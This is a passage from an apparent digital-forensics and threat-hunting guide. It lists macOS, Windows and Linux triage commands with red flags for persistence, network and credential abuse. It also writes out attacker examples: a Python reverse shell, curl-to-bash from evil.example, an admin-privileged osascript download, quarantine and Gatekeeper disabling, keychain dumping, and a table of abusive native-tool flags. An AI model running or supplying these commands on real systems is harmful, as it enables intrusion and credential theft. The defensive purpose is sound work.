| KeepAlive | keep job running | `true`<br>`{SuccessfulExit/Crashed}` | Respawns implant after kill |
| ProgramArguments | command array | `/bin/bash -c "curl <Place Holder> \| sh"`<br>`/tmp`<br>`~/Library`<br>`/Users/Shared` | Shell one-liner as the job |
| WatchPaths | trigger on file change | `~/Downloads` | Staged-execution trigger |
| StartInterval | periodic seconds | Short interval (60-300) | Beacon/polling |
| StartCalendarInterval | cron-like dict schedule | Odd hour/minute values | Scheduled exec |
| Program (legacy) | old command key | Legacy key | Legacy detection artifact |
| EnvironmentVariables | env for job | `PATH`<br>`/tmp` | Path hijack of tools the job calls |
| LimitLoadToSessionType | session scope | `Background`<br>`LoginWindow` | Hide from GUI/logged-out run |

### 3.3.1 Launchd Persistence

| Path | Role | Baseline note |
|---|---|---|
| `/Library/LaunchDaemons` | System-wide daemons, root, boot-time (RunAtLoad) | Third-party location, nothing here is Apple |
| `/Library/LaunchAgents` | System-wide agents, any user session | Third-party location, review everything |
| `~/Library/LaunchAgents` | Per-user agents | Most common malware persistence spot |
| `/System/Library/LaunchDaemons` | Apple daemons | Baseline only, any modification or unexpected addition is critical |
| `/System/Library/LaunchAgents` | Apple agents | Baseline only |
| `/private/var/db/com.apple.xpc.launchd/` | launchd state (disabled plists, per-service state) | Check for `disabled.*.plist` state files (verify filenames per version) |

```bash
launchctl list
```
**Red flags:** Unknown labels (random strings, misspelled Apple names), Status codes repeatedly non-zero (crash-looping persistence), jobs whose binary path is in `/tmp`, `/var/tmp`, or odd `~/Library/<Place Holder>` locations.

```bash
launchctl print system
```
**Red flags:** Services loaded from `/Library/LaunchDaemons` you don't recognize, `path` values pointing into user-writable dirs, `run at load` enabled for unknown binaries, `mach` services registered by unknown labels.

```bash
launchctl print gui/$(id -u)
```
**Red flags:** Unexpected agents, `standard out path` / `standard error path` writing to `/tmp`, agents whose `program` is a script or a renamed binary.

```bash
launchctl print user/$(id -u)
```
**Red flags:** Anything unexpected here, agents running with no GUI session (indicates user-domain trickery).

```bash
launchctl print-disabled system
launchctl print-disabled gui/$(id -u)
launchctl print-disabled user/$(id -u)
```
**Red flags:** Your EDR/AV/XProtect-related labels in the disabled list, a disabled system daemon you didn't disable.

```bash
sudo launchctl dumpstate > /tmp/launchd_dump.txt
```
**Red flags:** Labels/paths for anything not Apple- or vendor-signed, diff two dumps (before/after) to catch new jobs.

```bash
launchctl print system/com.apple.syslogd   # single-service deep dive, use label of interest
```
**Red flags:** Environment variables embedding URLs/keys, `sockets` with Listeners on odd ports.

```bash
sudo ls -laR /Library/LaunchDaemons /Library/LaunchAgents ~/Library/LaunchAgents
```
**Red flags:** World-writable plists (defaced/persistently-editable), root-owned files in `~/Library/LaunchAgents`, mtimes clustering around a compromise date.

```bash
sudo find /Library/LaunchDaemons /Library/LaunchAgents ~/Library/LaunchAgents -name '*.plist' -mtime -90 -print
```
**Red flags:** Any hit older than your change-control records say it should be.

```bash
plutil -p /Library/LaunchDaemons/com.example.evil.plist
```
**Red flags:** Keys below (RunAtLoad, KeepAlive, etc.) pointing at scripts or unusual binaries.

```bash
plutil -convert xml1 -o - /Library/LaunchDaemons/com.example.evil.plist
```
**Red flags:** Same as above, plus compare hash of binary vs converted for tamper analysis.

```bash
plutil -lint /path/to/plist
```
**Red flags:** Parser errors on plists that run successfully = suspicious editing.

```bash
defaults read /Library/LaunchDaemons/com.example.plist
```
**Red flags:** Same key checks as plutil, also usable on TCC-adjacent and SystemConfiguration plists.

#### Plist keys to focus on (attackers set these to auto-run and persist)

| Key | Meaning | Why suspicious |
|---|---|---|
| `RunAtLoad` = true | Starts at load/boot/login | Standard persistence switch |
| `KeepAlive` = true / dict | Restarts on exit or per `SuccessfulExit`/`FailedExit`/`PathState`/`NetworkState` | Crash-loop resilience, `NetworkState` = phone-home relaunch |
| `ProgramArguments` | argv array of the program | Check index 0 path carefully, spaces/odd naming |
| `Program` | Single program path (older key) | Same check |
| `WatchPaths` / `QueueDirectories` | Triggers on file/folder change | Dropper-style trigger persistence |
| `StartInterval` / `StartCalendarInterval` | Runs on a timer | Alternative to cron, e.g. every 60s |
| `MachServices` | Registers a Mach port name | Hidden IPC, hides process relationships, used for bootstrapping payloads |
| `LimitLoadToSessionType` | Aqua / Background / LoginWindow / SystemGlobal | Limits when agent runs, check for `LoginWindow` (runs pre-login) |
| `EnvironmentVariables` | Env for the job | Can embed C2 URLs, keys |
| `StandardOutPath` / `StandardErrorPath` | Log redirection | Attackers log payload output to `/tmp/<Place Holder>` |
| `UserName` / `GroupName` | Run-as identity | `root` for a third-party job = privilege persistence |

```bash
sudo ls -la /private/var/db/com.apple.xpc.launchd/
```
**Red flags:** `disabled.*.plist` entries for security tools, unexpected state files (verify filenames on target version).

```bash
sudo ls -la /etc/emond.d/rules/ && sudo plutil -p /etc/emond.d/rules/*.plist
```
**Red flags:** Any rule plist (they don't exist by default), `type` = "attack", triggers `startup`/`auth`, actions with `command`/`arguments` running as root, check `/var/log/emond.log` for executions.

```bash
crontab -l
sudo ls -la /usr/lib/cron/tabs/
sudo cat /usr/lib/cron/tabs/root
```
**Red flags:** Any crontab content for accounts that never had one, entries running scripts from `/tmp` or with `curl|sh` patterns, unknown files in `/usr/lib/cron/tabs`.

```bash
sudo ls -la /etc/periodic/daily /etc/periodic/weekly /etc/periodic/monthly
```
**Red flags:** Any script in these dirs beyond Apple's defaults, non-executable-looking binaries with 755 perms, scripts that curl/wget or write outside their dir.

### 3.3.2 Processes & Kernel

```bash
ps -eo pid,ppid,user,lstart,command
```
**Red flags:** PID 1 as a parent of odd children, start times clustered at compromise, command paths in `/tmp`, `/var/tmp`, `.`-relative, or renamed binaries (`/usr/bin/ls` that is not Apple-signed, verify with codesign).

```bash
ps aux | sort -nrk 3 | head -20
```
**Red flags:** Unknown processes pinned at high CPU, processes with names matching legit tools but odd args.

```bash
pgrep -fl 'curl|bash|python|osascript|socat|nc|ncat'
```
**Red flags:** Any interpreter process not tied to expected user activity, `nc`/`socat` listeners.

```bash
top -o cpu -l 2 -n 15 -stats pid,command,cpu,mem
```
**Red flags:** Same as ps, also watch for processes vanishing between samples (anti-forensics).

```bash
sample <pid> 5 -file /tmp/sample.txt
```
**Red flags:** Stack frames in unexpected dylibs (`/tmp/lib.dylib`), dlopen of odd paths, network/exec syscall chains.

```bash
sudo spindump <pid> 5 -file /tmp/spindump.txt
```
**Red flags:** Same as sample, kernel frames doing network I/O for a non-network process.

```bash
sudo lsof -p <pid>
```
**Red flags:** Open sockets to non-standard ports, files in `/tmp`, `/var/tmp`, `~/Library`, deleted-but-open files (see `+L1` below).

#### Kexts (legacy but still hunted)

```bash
kmutil showloaded
kmutil showloaded --list-only
```
**Red flags:** Any third-party bundle ID in the list, `kmutil showloaded --list-only` entries you can't map to installed software.

```bash
sudo ls -la /Library/Extensions /System/Library/Extensions
```
**Red flags:** Anything in `/Library/Extensions`, unexpected bundles in `/System/Library/Extensions` (baseline-compare).

```bash
kextstat | grep -v com.apple      # deprecated, verify availability on target version
```
**Red flags:** Non-Apple kexts loaded, missing kextstat binary = fully modern system (fine).

#### Gatekeeper, SIP, code signing

```bash
spctl --status
```
**Red flags:** "assessments disabled", Gatekeeper off is itself a finding, attacker ran `spctl --master-disable` or the equivalent.

```bash
spctl --assess -vv -t install /path/to/package.pkg
spctl --assess -vv --type execute /Applications/SomeApp.app
```
**Red flags:** `rejected` for software you're investigating, `accepted (source=Unnotarized Developer ID)` type results on fresh-looking tools.

```bash
spctl --master-disable   # only works with SIP disabled, legacy
```
**Red flags:** Assessments disabled system-wide, correlate with `spctl --status`.

```bash
spctl --add --label "AllowThis" /path/to/app
spctl --list
```
**Red flags:** Rules added for unsigned/unnotarized apps, labels that match malware names.

```bash
csrutil status
csrutil status --verbose # --verbose verify on target version
```
**Red flags:** "disabled", the single biggest indicator a Mac was compromised (or prepped), correlate with kexts and Gatekeeper state.

```bash
codesign -dv --verbose=4 /path/to/binary
```
**Red flags:** "Signature=adhoc" for anything not Apple-blessed, missing TeamIdentifier, authority chain ending in "unknown" or self-signed, identifier mismatched to name.

```bash
codesign --verify --deep --strict /path/to/binary
```
**Red flags:** "code object is not signed at all" for apps that should be, "invalid signature" on a renamed binary.

```bash
codesign -d --entitlements - /path/to/binary
```
**Red flags:** `com.apple.security.cs.allow-dyld-environment-variables`, `get-task-allow` (debugger), `com.apple.security.temporary-exception.*` on third-party tools.

```bash
xattr -lr /path/to/downloaded/file
```
**Red flags:** Quarantine flag present on malware samples, conversely, *missing* quarantine on files that must have had it (see next).

```bash
xattr -dr com.apple.quarantine /path/to/app   # attacker technique, run only on copies
```
**Red flags:** Finding quarantine stripped on a freshly downloaded file = deliberate evasion, quarantine value format is `0081;<hex timestamp>;<hex source app>;<UUID>`.

### 3.3.3 Network

```bash
sudo lsof -i -P -n
```
**Red flags:** Connections to known-bad IPs/ports, unrecognized processes holding sockets, high connection counts to one remote host (beaconing).

```bash
lsof -iTCP -sTCP:LISTEN -P -n
```
**Red flags:** Unknown listeners on high or ephemeral-looking ports, listeners from processes in `/tmp`, SSH on non-22 ports.

```bash
nettop -P -L 1
```
**Red flags:** A process silently pushing steady outbound traffic (exfil), traffic when the box should be idle.

```bash
netstat -an
```
**Red flags:** `ESTABLISHED`/`SYN_SENT` flood to one host, listening on odd ports.

```bash
arp -a
```
**Red flags:** Unexpected devices on the segment during an incident.

```bash
scutil --dns
```
**Red flags:** Unknown nameservers, search domains that resolve to attacker domains.

```bash
scutil --proxy
```
**Red flags:** Any proxy set that you didn't configure, PAC URL pointing to a remote host.

```bash
sudo dscacheutil -flushcache
sudo killall -HUP mDNSResponder
```
**Red flags:** (Operational note only), don't flush before capturing evidence.

```bash
cat /etc/hosts
ls -la /etc/resolver/
```
**Red flags:** Entries for Apple/known domains mapped to random IPs, resolver files for domains you don't operate.

```bash
pfctl -s info
sudo pfctl -s rules
sudo pfctl -s nat
```
**Red flags:** PF enabled with rules you didn't write, NAT rules redirecting traffic (traffic interception). Separate: `sudo /usr/libexec/ApplicationFirewall/socketfilterfw --getglobalstate` for the App Firewall.

```bash
sudo tcpdump -i en0 -n -s 0 -w /tmp/capture.pcap 'tcp port 443 or udp port 53'
```
**Red flags:** Long-lived TLS connections to unusual hosts (most C2 is TLS/QUIC-encrypted, correlate with lsof and unified log).

```bash
sudo plutil -p /Library/Preferences/SystemConfiguration/com.apple.wifi.known-networks.plist
```
**Red flags:** Enterprise-looking SSIDs the user can't explain, check `/etc/8021x/` for attacker-installed enterprise profiles (verify key names per version).

### 3.3.4 Persistence Misc

```bash
osascript -e 'tell application "System Events" to get the name of every login item'
```
**Red flags:** Login items you don't recognize, items pointing into `~/Library` or `/tmp`.

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm
```
**Red flags:** Unknown bundle IDs, items with `data` blobs that don't resolve to installed apps.

```bash
for f in ~/.zshrc ~/.zprofile ~/.zshenv ~/.zlogin /etc/zprofile /etc/zshrc /etc/zshenv /etc/profile ~/.bash_profile ~/.bashrc ~/.profile
do
  echo "== $f"
  cat "$f" 2>/dev/null
done
```
**Red flags:** `alias` to odd paths, `eval "$(curl <Place Holder>)"`, `source /tmp/<Place Holder>`, `exec` redirection, base64 payloads, `trap` on EXIT.

```bash
grep -rnE 'curl|wget|eval|exec|base64|/tmp/' ~/.zshrc ~/.zprofile /etc/zprofile /etc/zshrc 2>/dev/null
```
**Red flags:** Any hit, legit init files rarely download things.

```bash
ls -la ~/.ssh/
cat ~/.ssh/authorized_keys
cat ~/.ssh/config
```
**Red flags:** New `authorized_keys` entries (comment field shows key origin), `config` with `ProxyCommand` or `HostName` rewrites, `known_hosts` entries for attacker infrastructure.

```bash
sudo grep -iE 'PermitRootLogin|AuthorizedKeysFile|AuthorizedKeysCommand|PasswordAuthentication' /etc/ssh/sshd_config
```
**Red flags:** `PermitRootLogin yes`, `AuthorizedKeysCommand`/`AuthorizedKeysFile` pointing at scripts (root key injection), `PasswordAuthentication yes` when it was off.

```bash
sudo -l
```
**Red flags:** `(ALL) NOPASSWD: ALL` for non-admin users, custom commands with NOPASSWD.

```bash
sudo cat /etc/sudoers
sudo ls -la /etc/sudoers.d/
sudo cat /etc/sudoers.d/*
```
**Red flags:** Any file in `/etc/sudoers.d` you didn't create, `NOPASSWD` entries, weird `Cmnd_Alias` definitions.

```bash
dscl . -read /Groups/admin GroupMembership
```
**Red flags:** Unknown usernames, accounts that look typo'd or duplicate.

```bash
dscacheutil -q user -a uid 0
dscl . -list /Users UniqueID
```
**Red flags:** More than one UID-0 account, `root` with an unusual home dir or shell.

```bash
at -l
sudo ls -la /var/at/jobs /var/at/tabs # verify path on target version
```
**Red flags:** Any at job, enabled atrun without explanation.

### 3.3.5 Scripting Interpreters Abused on macOS

```bash
osascript -e 'do shell script "whoami; id"'
```
**Red flags:** In logs, `process == "osascript"` events with shell content, osascript spawned from mail/web processes.

```bash
osascript -e 'do shell script "curl -s http://x/ | sh" with administrator privileges'
```
**Red flags:** Admin-prompt abuse, users approving password dialogs for scripts, log traces of osascript running root-level commands.

```bash
osascript -l JavaScript -e 'app = Application.currentApplication(); app.includeStandardAdditions = true; app.doShellScript("whoami")'
```
**Red flags:** `.js` files under `~/Library` run by osascript, JXA one-liners in logs.

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("1.2.3.4",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```
**Red flags:** Any python3 process (presence itself is a signal), strings like `socket.connect`, `dup2`, `/bin/sh`.

```bash
perl -e '<Place Holder>'
ruby -e '<Place Holder>'    # /usr/bin/perl and /usr/bin/ruby ship with macOS (versions verify)
```
**Red flags:** Interpreter processes with no TTY/script, `-e` blobs with network code.

```bash
curl -s https://evil.example/x.sh | bash
```
**Red flags:** In unified log: `processImagePath CONTAINS "curl"` + `process == "bash"` pairs, shell history hits, note curl downloads carry **no quarantine flag** (unlike browsers).

```bash
launchctl setenv PATH /tmp/evil:$PATH
launchctl getenv PATH
```
**Red flags:** PATH entries pointing at user-writable dirs, `getenv` showing injected vars, also check `launchctl getenv DYLD_INSERT_LIBRARIES` (dylib injection).

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db "SELECT service,client,auth_value FROM access"
```
**Red flags:** Denied (0) → allowed (2) flips on sensitive services for unknown apps.

```bash
swift -e 'import Foundation; print(ProcessInfo.processInfo.environment)'   # brief
```
**Red flags:** Swift processes with embedded scripts, CLT install at compromise time.

```bash
ls -la ~/Library/Services/ /Library/Services/   # Automator/Services workflows (brief)
```
**Red flags:** `.workflow` bundles appearing unprompted, workflows containing shell actions.

### 3.3.6 Files & Artifacts

```bash
mdls /path/to/file
```
**Red flags:** Files whose where-froms URL is odd, birth/modified mismatches.

```bash
mdfind 'kMDItemWhereFroms == "*evil.example*"'
mdfind 'kMDItemWhereFroms == "*"' -onlyin ~/Downloads
```
**Red flags:** Any hit for attacker domains, large clusters of downloads before an incident, note Spotlight index gaps (external volumes, recent files, disabled indexing).

```bash
sudo find / -xdev -type f -mtime -7 2>/dev/null
```
**Red flags:** New/modified files in `/Library`, `/usr/local`, `/etc`, `~/Library` during the incident window.

```bash
ls -laO@ /path/to/file
```
**Red flags:** `uchg`/`uappnd` (immutable, attacker or defender locking files), `hidden` (attacker hides with `chflags hidden`), `restricted` (SIP-protected, odd on non-Apple files), `compressed` (APFS).

```bash
xattr -l /path/to/file
xattr -lr /path/to/dir
```
**Red flags:** `com.apple.quarantine` missing where expected, `com.apple.provenance` anomalies, unknown custom attributes.

```bash
stat -x /path/to/file
```
**Red flags:** Mtime older than birth (timestomping via `setfile -d/-m` can't rewrite birth), birth time during incident window.

```bash
sudo lsof +L1
```
**Red flags:** Any deleted-but-open executable/shell/script, processes whose binary is gone = live-memory-only threat.

```bash
sudo fs_usage -w -f filesystem
```
**Red flags:** Reads/writes to config, plists, and TCC paths by unexpected processes.

```bash
sudo opensnoop   # DTrace-based, requires SIP disabled, largely unavailable on modern macOS
```
**Red flags:** Use `fs_usage` or Endpoint Security telemetry instead on modern systems, opensnoop failing to run is expected, not suspicious.

```bash
strings -a /path/to/binary | grep -iE 'http://|https://|curl|socket|reverse|/bin/sh|base64'
```
**Red flags:** C2-looking URLs, shell/exec strings in a GUI app, base64 blobs.

```bash
otool -L /path/to/binary
```
**Red flags:** Dylibs from `/tmp`, user-writable paths, or `@executable_path` oddities.

### 3.3.7 TCC / Privacy

| DB | Path | Notes |
|---|---|---|
| System TCC | `/Library/Application Support/com.apple.TCC/TCC.db` | Protected: needs Full Disk Access + SIP considerations |
| User TCC | `~/Library/Application Support/com.apple.TCC/TCC.db` | Also FDA-protected on Catalina+ |

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db "SELECT service, client, client_type, auth_value, auth_reason, last_modified FROM access ORDER BY last_modified DESC"
```
**Red flags:** `auth_value` flips on Accessibility, Screen Recording, Full Disk Access (`kTCCServiceSystemPolicyAllFiles`), AppleEvents for unknown apps, recent `last_modified` on sensitive services.

| `auth_value` | Meaning |
|---|---|
| 0 | Denied |
| 2 | Allowed |
| 3 | Limited (verify on target version) |

```bash
systemextensionsctl list
```
**Red flags:** Unknown `endpoint-extension` or `network-extension` bundle IDs, states stuck in "waiting"/"terminated" (unapproved = suspicious install attempt).

```bash
sudo log show --predicate 'subsystem == "com.apple.endpointsecurity"' --last 1d
```
**Red flags:** No ES client loaded at all on a managed host, ES framework errors at incident time, correlate with `systemextensionsctl list`.

### 3.3.8 Key macOS Event Sources

```bash
sudo log show --predicate 'eventMessage CONTAINS[c] "XProtect"' --last 30d
```
**Red flags:** XProtect detections of malware families you're hunting, check XProtect signature version in `/Library/Apple/System/Library/CoreServices/XProtect.bundle` (verify path per version).

```bash
sudo log show --predicate 'process == "syspolicyd"' --info --debug --last 7d
```
**Red flags:** Gatekeeper rejections followed by same-binary executions (bypass attempts), `assessments disabled` state changes.

```bash
security find-generic-password -a <account-name> -g   # interactive, use on suspects
```
**Red flags:** In scripts/logs: `security find-generic-password` invocations, `-g` flag, for accounts you don't expect.

```bash
security dump-keychain ~/Library/Keychains/login.keychain-db
```
**Red flags:** Evidence of this command's usage in attacker tooling/scripts, keychain DBs at `~/Library/Keychains/login.keychain-db` and `/Library/Keychains/System.keychain` accessed at odd times.

```bash
sudo lsof | grep -i keychain
```
**Red flags:** Script interpreters (osascript, python) or unknown binaries with keychain files open.

```bash
tail -50 /var/log/install.log
```
**Red flags:** Installer runs at odd hours, packages from non-Apple origins (check `Receipts` in `/var/db/receipts` for a persistent install record).

#### Source-of-truth summary

| Event | Where it lives |
|---|---|
| TCC grants/denies | Unified log `subsystem == "com.apple.TCC"` + TCC.db |
| Gatekeeper decisions | Unified log `process == "syspolicyd"` + `/var/db/SystemPolicyConfiguration/` (sqlite, root) |
| XProtect detections | Unified log (`eventMessage CONTAINS "XProtect"`) |
| sudo/auth | Unified log (`process == "sudo"`) + `/var/log/system.log` |
| Logins | `last` (`/var/log/wtmp`) |
| Installs | `/var/log/install.log`, `/var/db/receipts` |
| Crash/report data | `/Library/Logs/DiagnosticReports`, `~/Library/Logs/DiagnosticReports` |

# Appendix A: Top-10 Rapid Triage Commands per OS

## Windows

```powershell
Get-WinEvent -FilterHashtable @{
    LogName='Security'
    Id=4624,4625
    StartTime=(Get-Date).AddDays(-7)
  } -MaxEvents 5000
```
Red flags: 4625 spikes (spraying), 4624 LogonType 3/10 from unexpected IPs.

```powershell
Get-WinEvent -FilterHashtable @{
    LogName='Microsoft-Windows-PowerShell/Operational'
    Id=4104
  } -MaxEvents 500 | Where-Object { $_.Message -match 'IEX|DownloadString|Invoke-WebRequest|-enc |-e\s+[A-Za-z0-9+/=]{50,}' } | Format-List TimeCreated, UserId, Message
```
Red flags: download/execute primitives, base64 blobs, `amsiInitFailed`, Invoke-Mimikatz.

```powershell
Get-CimInstance Win32_Process | Select-Object ProcessId,ParentProcessId,ExecutablePath,CommandLine | Where-Object { $_.CommandLine -match '-enc\s|-w\s+hidden|-executionpolicy bypass|iex|certutil.*-urlcache|bitsadmin' }
```
Red flags: `-nop -sta -w hidden -enc`, `-ep bypass`, Office->powershell parents.

```powershell
Get-NetTCPConnection -State Established | Select-Object LocalAddress,LocalPort,RemoteAddress,RemotePort,OwningProcess | ForEach-Object { $_ | Add-Member -NotePropertyName Proc -NotePropertyValue (Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).ProcessName -PassThru } | Format-Table -AutoSize
```
Red flags: system procs to odd ports (4444/8888/9001), long-lived foreign connections, periodic intervals.

```powershell
Get-ChildItem C:\Windows\Temp,C:\Users\Public,C:\ProgramData -Force -Recurse -ErrorAction SilentlyContinue | Where-Object { $_.Extension -in '.ps1','.exe','.dll','.vbs','.js','.hta','.scr','.bat' -and $_.LastWriteTime -gt (Get-Date).AddDays(-30) } | Format-Table FullName,Length,LastWriteTime -AutoSize
```
Red flags: scripts/binaries in Temp/Public/ProgramData, write times aligned with intrusion.

```powershell
Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run','HKCU:\Software\Microsoft\Windows\CurrentVersion\Run','HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce','HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce' | Format-List
```
Red flags: values in Temp/AppData, base64/`-enc` in value data.

```powershell
Get-CimInstance Win32_Service | Select-Object Name,State,StartMode,StartName,PathName | Where-Object { $_.PathName -match 'temp|programdata|users\\.*public|appdata' }
```
Red flags: PathName in Temp/Public, StartName=LocalSystem, masquerades.

```powershell
Get-DnsClientCache | Select-Object Entry,Data | Sort-Object Entry -Unique
```
Red flags: unknown domains, DGA labels, typosquats of legit brands.

```powershell
Get-LocalUser | Select-Object Name,Enabled,PasswordRequired,PasswordLastSet,LastLogon
Get-LocalGroupMember -Group Administrators
```
Red flags: new accounts (4720), unexpected admin members, PasswordRequired=False.

```powershell
Get-MpThreatDetection | Select-Object InitialDetectionTime,ThreatID,Resources | Sort-Object InitialDetectionTime -Descending
```
Red flags: unknown detections, detections paired with 1118/1119 (remediation failed).

## Linux

```bash
ss -tanp
```
Red flags: LISTEN on 4444/6667/31337/high ports, ESTABLISHED to rare IPs, TIME_WAIT/SYN_SENT storms.

```bash
last -F -a | head -50
```
Red flags: foreign IPs/odd hours, service accounts logging in, double sessions.

```bash
grep -E 'Accepted|Failed password|session opened' /var/log/auth.log | tail -50
```
Red flags: Failed-password bursts followed by Accepted (->).

```bash
journalctl -xe
```
Red flags: crashes/OOM before incident time (mining), restarts of odd units.

```bash
systemctl list-unit-files --state=enabled
```
Red flags: unknown units, spoofed names (`sshdd`, `systemd-update`).

```bash
ls -la /etc/cron* /var/spool/cron/ 2>/dev/null
```
Red flags: new entries, scripts from /tmp, recent mtimes.

```bash
find /tmp /dev/shm /var/tmp -xdev -type f -perm -u+x 2>/dev/null -ls
```
Red flags: executables, hidden dot-binaries, recent mtimes.

```bash
find / -xdev -type f -mmin -60 2>/dev/null -ls | head -60
```
Red flags: new binaries/scripts in /etc, /usr/local, new .so files.

```bash
grep -E 'base64|/dev/tcp|nc |ncat|socat|python.*pty|mkfifo|exec [0-9]<>' /root/.bash_history ~/.bash_history 2>/dev/null
```
Red flags: any match (also `sudo su`, cron writes).

```bash
awk -F: '$3==0{print}' /etc/passwd
```
Red flags: any account besides root with UID 0.

## macOS

```bash
ps -eo pid,ppid,user,lstart,command
```
Red flags: PID-1 as parent of odd children, /tmp paths, renamed binaries, clustered starts.

```bash
ps aux | sort -nrk 3 | head -20
```
Red flags: unknown processes pinned at high CPU with odd args.

```bash
sudo lsof -i -P -n
```
Red flags: connections to known-bad IPs, unrecognized holders, beacon counts.

```bash
launchctl list
```
Red flags: unknown labels, crash-looping, binary in /tmp or ~/Library.

```bash
sudo ls -laR /Library/LaunchDaemons /Library/LaunchAgents ~/Library/LaunchAgents
```
Red flags: world-writable plists, mtimes clustering at compromise date.

```bash
sudo log show --last 1h
```
Red flags: error/fault clusters, unusual process launches.

```bash
log show --predicate 'process == "bash"' --last 24h
```
Red flags: bash from non-shell parents (web/python/osascript), `-c` with curl/nc/base64.

```bash
mdfind 'kMDItemWhereFroms == "*"c' -onlyin ~/Downloads
```
Red flags: hits for attacker domains, download clusters before an incident.

```bash
spctl --status
csrutil status
```
Red flags: `assessments disabled`, SIP disabled, biggest compromise indicator.

```bash
last -30
```
Red flags: sessions at odd hours, reboots you can't explain.

# Appendix B: Master Suspicious-Flags Table (Every Native Tool)

One row per native command-line tool covered in this document. Categories describe each tool's typical abuse: download/execution, recon/network, persistence, credential access, defense evasion / anti-forensics, lateral movement, exfil/staging.

## Windows A-Z

| Tool | Suspicious flags/parameters | One-word abuse category |
|---|---|---|
| arp | `-a` | Recon |
| assoc | `.ext=progid` | Persistence |
| at | `HH:MM /interactive cmd /c` | Persistence |
| attrib | `+h +s +r` | Evasion |
| bcdedit | `/set {globalsettings} advancedoptions true` | Evasion |
| bitsadmin | `/create /addfile /setnotifycmdline /resume` | Download |
| cacls | `/e /g everyone:F /t` | Evasion |
| certoc | `-LoadDLL` | Execution |
| certreq | `-Post -config <URL>` | Transfer |
| certutil | `-urlcache -split -f`<br>`-decode`<br>`-exportPFX` | Download |
| cipher | `/w:C:\` | Evasion |
| clip | `\| clip` | Theft |
| cmd | `/c`<br>`/k`<br>`/v:on` | Execution |
| cmdkey | `/generic: /add: /list` | Creds |
| cmdl32 | `/vpn /lan <config>` | Download |
| cmstp | `/ni /s <inf>` | Execution |
| comp | `-` | None |
| compact | `/c /s` | Archive |
| control | `<dll>/<cpl>` | Execution |
| copy | `/y /b +` | Staging |
| csc | `/out: /target:exe` | Compile |
| cscript | `//e:vbs //nologo` | Execution |
| curl | `-k -o --data` | Download |
| del | `/f /s /q /a` | Cleanup |
| diantz | `/f <ddf>` | Archive |
| dir | `/a /s /b` | Recon |
| diskpart | `/s`<br>`clean`<br>`attach vdisk` | Destruction |
| diskshadow | `/s <script>`<br>`exec` | Creds |
| dism | `/image: /apply-image` | Modify |
| dllhost | `/Processid:{GUID}` | Execution |
| driverquery | `/v /fo csv` | Recon |
| dsadd | `-pwd -memberof` | Persistence |
| dsget | `-memberof -samid` | Recon |
| dsmod | `-pwd -memberof` | Persistence |
| dsmove | `-newparent` | Evasion |
| dsquery | `-filter -limit 0` | Recon |
| esentutl | `/y /d /o /p` | Creds |
| eventvwr | None | Execution |
| expand | `-f:*` | Extract |
| explorer | `/root,"<exe>"` | Execution |
| extrac32 | `/Y /E /L` | Extract |
| findstr | `/s /i /m` | Recon |
| forfiles | `/c "cmd /c <Place Holder>"` | Execution |
| format | `/q /y` | Destruction |
| fsutil | `usn deletejournal /d` | Evasion |
| ftp | `-s:<script> -n -i` | Exfil |
| gacutil (third-party) | `/i /if /u /il` | Persistence |
| Get-WmiObject/gwmi | `Win32_Process -ComputerName <host>` | Recon |
| getmac | `/s /u /p` | Recon |
| gpresult | `/R /Z /H /USER` | Recon |
| gpupdate | `/force /target:user /sync /boot` | Policy |
| hh | `<file.chm>`<br>`http://<Place Holder>chm` | Execution |
| hostname | None | Recon |
| icacls | `/grant Everyone:F /T /C /Q /inheritance:r /setowner` | Evasion |
| ie4uinit | `-basesettings` | Execution |
| ieexec | `<URL-to-assembly>` | Execution |
| iexpress | `/N /Q /M`<br>`/C:"cmd /c <Place Holder>"` | Execution |
| iisreset | `/start /stop /restart` | Service |
| InstallUtil | `/logfile= /LogToConsole=false /U` | Execution |
| ipconfig | `/all /displaydns /flushdns` | Recon |
| klist | `get <SPN>`<br>`purge`<br>`tgt`<br>`-li` | Credentials |
| ksetup | `/setdomain /mapuser /addkdc` | Credentials |
| ktpass | `/mapuser /pass /out <keytab>` | Credentials |
| lodctr | `/M:<manifest>`<br>`/r` | Persistence |
| logman | `create counter -rc -u -b/-e -r` | Persistence |
| logoff | `<sessionid> /server:<host>` | Session |
| lpksetup | `/i * /s /p <path>`<br>`/u` | Execution |
| makecab | `/f`<br>`/d CabinetName=` | Collection |
| mklink | `/D <link> <target>`<br>`/J` | Evasion |
| mofcomp | `<file>.mof` | Persistence |
| mountvol | `<path> \?\Volume{GUID}` | Evasion |
| msbuild | `<payload>.csproj`<br>`/p:` | Execution |
| msdt | `ms-msdt:/id PCWDiagnostic /skip /param`<br>`/filename` | Execution |
| mshta | `<url>.hta`<br>`javascript:`<br>`vbscript:` | Execution |
| msiexec | `/i <msi> /qn`<br>`/a`<br>`/j` | Execution |
| msinfo32 | `/report`<br>`/computer` | Recon |
| mstsc | `/v:<host>` | Lateral |
| nbtstat | `-a`<br>`-A`<br>`-c` | Recon |
| net | `user/add`<br>`localgroup`<br>`share`<br>`use` | Recon |
| netdom | `query workstation /domain:` | Recon |
| netsh | `advfirewall set allprofiles state off`<br>`wlan show profile <Place Holder> key=clear`<br>`interface portproxy add` | Evasion |
| netstat | `-ano`<br>`-b` | Recon |
| nltest | `/dclist:`<br>`/dsgetdc:`<br>`/domain_trusts` | Recon |
| nslookup | `-type=TXT` | Exfil |
| ntdsutil | `"activate instance ntds" "ifm" "create full"` | Credential |
| odbcconf | `/S /A {regsvr <dll>}` | Execution |
| openfiles | `/query /v`<br>`/disconnect` | Recon |
| pathping | `<host>`<br>`-n` | Recon |
| ping | `-t`<br>`-n 1 -l <size>` | Beacon |
| pnputil | `/add-driver <inf> /install` | Persistence |
| printbrm | `-b -d <dir> -f <zip>`<br>`-r -f <zip> -d <dir>` | Collection |
| psexec | `\\host -u -p <cmd>` | Lateral |
| psr | `/start /output /sc 1 /gui 0` | Collection |
| query | `user`<br>`session`<br>`process` | Recon |
| quser | `/server:` | Recon |
